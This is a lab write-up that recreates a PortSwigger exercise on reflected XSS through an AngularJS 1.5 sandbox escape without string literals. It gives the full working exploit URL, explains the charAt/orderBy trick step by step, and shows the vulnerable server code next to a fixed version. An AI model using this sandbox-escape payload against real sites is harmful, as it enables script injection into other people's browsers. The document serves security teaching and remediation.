# Lab: Reflected XSS with AngularJS sandbox escape without strings

> **PortSwigger Web Security Academy — EXPERT** · white-box reimplementation (Node.js/Express + Docker)
>
> **Original lab:** [Reflected XSS with AngularJS sandbox escape without strings](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings)
> **Objective:** perform a cross-site scripting attack that escapes the AngularJS sandbox and calls the `alert()` function, **without using any string literals** (no single or double quotes).

A hands-on, white-box recreation: instead of black-box clicking, you read the exact source that makes this lab solvable, trace the data flow through the AngularJS expression sandbox, chain the `orderBy` filter trick, and then reproduce the official solution against your own container.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `lab` | http://localhost:4900 | **Vulnerable** server (`server.js`, AngularJS 1.5.0) — attack this one |
| `lab-secure` | http://localhost:4901 | **Fixed** server (`secure-server.js`, AngularJS 1.7.9) — compare, see the fixes |

No Docker? `npm install && npm start` (Node >= 18).

```bash
# Rebuild after editing code
docker compose up --build -d
# Watch logs
docker compose logs -f lab
```

---

## 2. The challenge

The app is a search page built with **AngularJS 1.5.0** (which still ships the expression sandbox). The **raw URL query string** is reflected into an `ng-init` attribute:

```html
<div ng-app>
  <p ng-init="${filtered}">You searched for: {{ search }}</p>
</div>
```

An input filter strips single quotes (`'`) and double quotes (`"`) — this is the **"without strings"** constraint. You cannot write `alert('x')` or `alert("x")`.

The AngularJS expression sandbox (present in versions 1.2–1.5) is supposed to prevent dangerous expressions like `alert(1)` from executing. The challenge is to **escape the sandbox** and call `alert(1)` **without using any string literals**.

---

## 3. Step-by-step solution (mirrors the official one)

### The exploit URL

```
http://localhost:4900/?search=1&sp=toString().constructor.prototype;sp.charAt%3d%5b%5d.join;%5b1%5d%7corderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

**Official PortSwigger solution** (for reference):

```
?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

> **Note on our adaptation:** The official exploit chains `toString().constructor.prototype.charAt=[].join` directly. In AngularJS 1.5.0's sandbox, direct assignment to a `.constructor.prototype.X` chain triggers the `isecfn` (unsafe function constructor) check. We use an intermediate scope variable `sp` to bypass this: `sp=toString().constructor.prototype;sp.charAt=[].join`. The exploit chain is identical — the sandbox is still broken the same way.

Decoded query string (what the server reflects into `ng-init` after converting `&` to `;`):

```
search=1;sp=toString().constructor.prototype;sp.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```

(The trailing `=1` is stripped by the server — it would cause an lval error in the AngularJS parser and is irrelevant to the exploit.)

### How it works (step by step)

The payload is injected into `ng-init`, so AngularJS evaluates it as a multi-statement expression separated by `;`.

**Step 1 — Obtain a string without quotes**

```js
toString()
```

`toString()` called on the scope object invokes `Object.prototype.toString`, which returns the string `"[object Object]"`. This gives us a string value **without using any quote characters**.

**Step 2 — Get `String.prototype` via an intermediate variable**

```js
sp = toString().constructor.prototype
```

- `toString()` returns `"[object Object]"` (a string)
- `.constructor` is `String` (the String constructor function)
- `.prototype` is `String.prototype`
- We store it in scope variable `sp` to avoid the sandbox's `isecfn` check on direct chained assignment

**Step 3 — Overwrite `String.prototype.charAt`**

```js
sp.charAt = [].join
```

We assign `[].join` (which is `Array.prototype.join`) to `String.prototype.charAt`.

Now `String.prototype.charAt` is **replaced** with `Array.prototype.join`. Any call to `someString.charAt(0)` will now behave like calling `.join(0)` on the string — it coerces the string to an array-like and joins it. For example, `"abc".charAt(0)` returns `"a0b0c"` instead of `"a"`.

**Step 4 — Build the payload string with `fromCharCode`**

```js
toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```

This calls `String.fromCharCode(...)` with character codes:

| Code | Char |
|------|------|
| 120  | `x`  |
| 61   | `=`  |
| 97   | `a`  |
| 108  | `l`  |
| 101  | `e`  |
| 114  | `r`  |
| 116  | `t`  |
| 40   | `(`  |
| 49   | `1`  |
| 41   | `)`  |

Result: the string `"x=alert(1)"` — **built without any quote characters**.

**Step 5 — Pipe through the `orderBy` filter**

```js
[1] | orderBy : toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```

The `orderBy` filter receives the array `[1]` and the predicate string `"x=alert(1)"`.

Internally, `orderBy` does something like:

```js
// Check for descending (-) or ascending (+) prefix
var descending = predicate.charAt(0) === '-';
if (descending || predicate.charAt(0) === '+') {
    predicate = predicate.substring(1);
}
// ...
// Then it parses the predicate as an AngularJS expression:
var getter = $parse(predicate);
```

But `predicate.charAt` is now `Array.prototype.join` (from Step 3)! So `predicate.charAt(0)` does NOT return `"x"` — it returns garbage. The check for `-` or `+` fails, so the predicate passes through unchanged.

**Step 6 — The sandbox check is defeated**

When `orderBy` calls `$parse("x=alert(1)")`, the AngularJS sandbox inspects the expression to ensure it doesn't contain dangerous constructs (like calling `alert`). The sandbox's safety checks rely on `String.prototype.charAt` internally (e.g., `ensureSafeMemberName` uses `charAt` to inspect identifier characters).

Since `charAt` is now broken (it's `Array.prototype.join`), the sandbox's safety checks **fail to detect** that `alert` is a dangerous function. The sandbox effectively lets the expression through.

**Step 7 — `alert(1)` executes**

The parsed expression `x=alert(1)` is evaluated:
- `alert(1)` is called → **XSS achieved**
- The return value is assigned to `x` on the scope

---

## 4. White-box: what the vulnerable code actually looks like

Everything is in [`server.js`](server.js):

```js
app.get('/', (req, res) => {
    // Get the RAW query string (everything after ?)
    const rawQuery = req.url.includes('?')
        ? req.url.split('?').slice(1).join('?')
        : '';

    // URL-decode it
    let decoded;
    try { decoded = decodeURIComponent(rawQuery); }
    catch(e) { decoded = rawQuery; }

    // Convert & to ; (AngularJS 1.5.0 doesn't support & as operator)
    let expression = decoded.replace(/&/g, ';');
    // Strip trailing =N (would cause lval error, irrelevant to exploit)
    expression = expression.replace(/=\d+$/, '');

    // Input filter: block single and double quotes ("without strings")
    const filtered = expression.replace(/['"]/g, '');

    // VULNERABILITY: raw query string reflected into ng-init attribute
    const html = `...<p ng-init="${filtered}">You searched for: {{ search }}</p>...`;
    res.send(html);
});
```

**Data flow of the attack:**

```
attacker URL
   │  ?search=1&sp=toString().constructor.prototype;sp.charAt=[].join;
   │  [1]|orderBy:toString().constructor.fromCharCode(120,61,...,41)=1
   ▼
GET /
   │
   ├─ raw query string URL-decoded
   ├─ & converted to ; (statement separator)
   ├─ trailing =1 stripped
   ├─ quotes (', ") stripped  →  "without strings" filter
   └─ remainder placed verbatim into:  ng-init="..."
         │
         ▼
   AngularJS bootstraps → evaluates ng-init as expression
         │
         ├─ search=1                          (set search var)
         ├─ sp=toString().constructor.prototype  (sp = String.prototype)
         ├─ sp.charAt=[].join                 (break charAt)
         ├─ fromCharCode(...) → "x=alert(1)"  (build payload string)
         ├─ [1]|orderBy:"x=alert(1)"
         │     ├─ orderBy calls predicate.charAt(0) → broken, returns garbage
         │     ├─ prefix check fails → predicate passes through
         │     └─ $parse("x=alert(1)") → sandbox checks use broken charAt
         │           → sandbox fails to detect 'alert' as dangerous
         ▼
   x = alert(1)  →  alert(1) fires  →  XSS achieved
```

### Why the sandbox matters

AngularJS 1.2–1.5 ships an **expression sandbox** that inspects expressions before evaluating them, blocking access to dangerous globals like `window`, `document`, `alert`, etc. The sandbox's checks internally use `String.prototype.charAt` to analyze identifiers and string contents (specifically in `ensureSafeMemberName` and the lexer).

By overwriting `charAt` with `Array.prototype.join`, we **break the sandbox's ability to inspect strings correctly**, causing it to fail to detect `alert` as a dangerous function call. The expression `x=alert(1)` sails through the broken sandbox and executes.

### Why the intermediate variable `sp` is needed

In AngularJS 1.5.0's sandbox, direct assignment to a chained `.constructor.prototype.X` path triggers the `isecfn` (is constructor function) safety check. By first storing `String.prototype` in a scope variable `sp`, the subsequent `sp.charAt = [].join` assignment is treated as a normal property assignment on a plain object — the sandbox doesn't flag it.

---

## 5. The fixes ([`secure-server.js`](secure-server.js))

The secure build (port **4901**) applies three fixes:

### Fix #1 — Never reflect raw input into an AngularJS expression context

```js
// VULNERABLE: raw query string in ng-init (expression context = code)
<p ng-init="${filtered}">

// SECURE: only the search param, HTML-escaped, as a JSON string literal (data)
<p ng-init="search = ${JSON.stringify(safeSearch)}">
```

The secure server reads only `req.query.search`, HTML-escapes it, and embeds it as a **JSON string literal** inside `ng-init`. AngularJS evaluates `search = "..."` as a simple assignment of a string value — it is **data, not code**. Even if the sandbox were bypassed, there is no expression injection because the attacker cannot break out of the string literal (quotes are HTML-escaped, and JSON.stringify produces a safe literal).

### Fix #2 — Upgrade to AngularJS 1.7.9 (sandbox removed)

AngularJS 1.6+ **removed the expression sandbox entirely**. Expressions are now evaluated as plain JavaScript with full trust. While this sounds dangerous, it is safe **as long as user input is never placed in an expression context** (which Fix #1 ensures). The sandbox was always a weak defence — it was repeatedly bypassed (this lab is one of many published bypasses).

### Fix #3 — Content-Security-Policy (defence in depth)

```js
res.setHeader('Content-Security-Policy',
    "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'");
```

Even if an XSS were somehow introduced, inline scripts would be blocked by the CSP.

### Comparison table

| Attack input | Vulnerable (4900) | Fixed (4901) |
|---|---|---|
| Sandbox escape payload | **alert(1) fires** | Payload treated as data, no execution |
| `?search=<script>alert(1)</script>` | Reflected into ng-init | HTML-escaped, rendered as inert text in `{{ }}` |
| Full exploit chain | Sandbox bypassed, alert fires | Only `search` param read, rest ignored, value escaped |

---

## 6. Automated verification

```bash
cd tests
npm install puppeteer
node verify.js
```

Expected output:

```
========================================
  AngularJS Sandbox Escape (without strings)
  Verify Script
========================================

=== Testing VULNERABLE server (port 4900) ===
[OK]   alert() was called on vulnerable server! message="1"
[OK]   alert message is "1" (correct: alert(1))

=== Testing SECURE server (port 4901) ===
[OK]   alert() was NOT called on secure server (correct)
[OK]   String.prototype.charAt is intact on secure server (returns "a")

=== Testing normal page (no exploit) ===
[OK]   Normal page renders with correct title "Search"
[OK]   Page shows search results section
[OK]   No alert on normal page (correct)

========================================
  Results: 7 passed, 0 failed
========================================

RESULT: SOLVED
```

---

## 7. Learning checklist

- [ ] Explain why the AngularJS expression sandbox exists and what it protects against.
- [ ] Explain how `toString()` on a scope object returns a string without using quotes.
- [ ] Explain why an intermediate variable (`sp`) is needed to bypass the `isecfn` check.
- [ ] Explain the `orderBy` filter trick: how overwriting `charAt` breaks the sandbox.
- [ ] Explain why `fromCharCode` is used to build the payload string.
- [ ] Explain how `orderBy` internally calls `$parse` on the predicate string.
- [ ] Reproduce the exploit URL against `localhost:4900`.
- [ ] Explain why upgrading to AngularJS 1.6+ (sandbox removed) is a valid fix **when combined with not reflecting into expression contexts**.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Reflected XSS with AngularJS sandbox escape without strings](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings).*
